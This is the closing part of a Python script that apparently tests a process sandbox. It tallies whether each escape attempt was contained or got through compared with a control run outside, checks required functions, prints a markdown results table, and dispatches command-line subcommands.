            rows, counts = [], {"held": 0, "GOT THROUGH": 0, "not tested": 0}
            for item, kind, job in caged:
                (control, control_text), (through, text) = controls[item].result(), job.result()
                if through:
                    verdict = "GOT THROUGH"
                elif control and through is False:
                    verdict = "held"
                else:
                    verdict = "not tested"
                counts[verdict] += 1
                shown = "yes: " if control else "**no**: "
                rows.append((item.name, kind, shown + one_line(control_text), one_line(text),
                             verdict if verdict == "held" else f"**{verdict}**"))
            good = [(item.name, kind, job.result()) for item, kind, job in must]
    finally:
        targets.close()
    lines = ["| Attack | Cage | Control works outside | In the cage | Result |", "|---|---|---|---|---|",
             *("| " + " | ".join(row) + " |" for row in rows), "",
             "| Must work | Cage | Result |", "|---|---|---|",
             *(f"| {name} | {kind} | {'yes' if ok else '**NO**'}: {one_line(text)} |"
               for name, kind, (ok, text) in good), "",
             f"**{counts['held']} held, {counts['GOT THROUGH']} got through, "
             f"{counts['not tested']} not tested, {sum(not ok for *_, (ok, _) in good)} of "
             f"{len(good)} needs unmet, {time.monotonic() - started:.0f} s.**"
             + ("" if with_filter else " Without the seccomp filter."), ""]
    text = "\n".join(lines).replace(getpass.getuser(), "user")
    print(text)
    if out:
        with open(out, "a") as file:
            file.write(text)
    return 1 if counts["GOT THROUGH"] else 2 if any(not ok for *_, (ok, _) in good) else 0


def main():
    command = sys.argv[1:2]
    if command == ["do"]:
        payload(sys.argv[2], json.loads(sys.argv[3]))
    elif command == ["beat"]:
        beat(sys.argv[2])
    elif command == ["serve"]:
        serve_as_root(*sys.argv[2:])
    elif command == ["hstack"]:
        spec, start, with_filter = json.loads(sys.argv[2])
        if spec:
            cage.start(spec, start, dict(os.environ), with_filter).wait()
        else:
            subprocess.Popen(start, start_new_session=True).wait()
    else:
        words, out = sys.argv[1:], None
        if "--out" in words:
            at = words.index("--out")
            out = words[at + 1]
            del words[at:at + 2]
        with_filter = "--no-filter" not in words
        sys.exit(judge([word for word in words if word != "--no-filter"], with_filter, out))


if __name__ == "__main__":
    main()
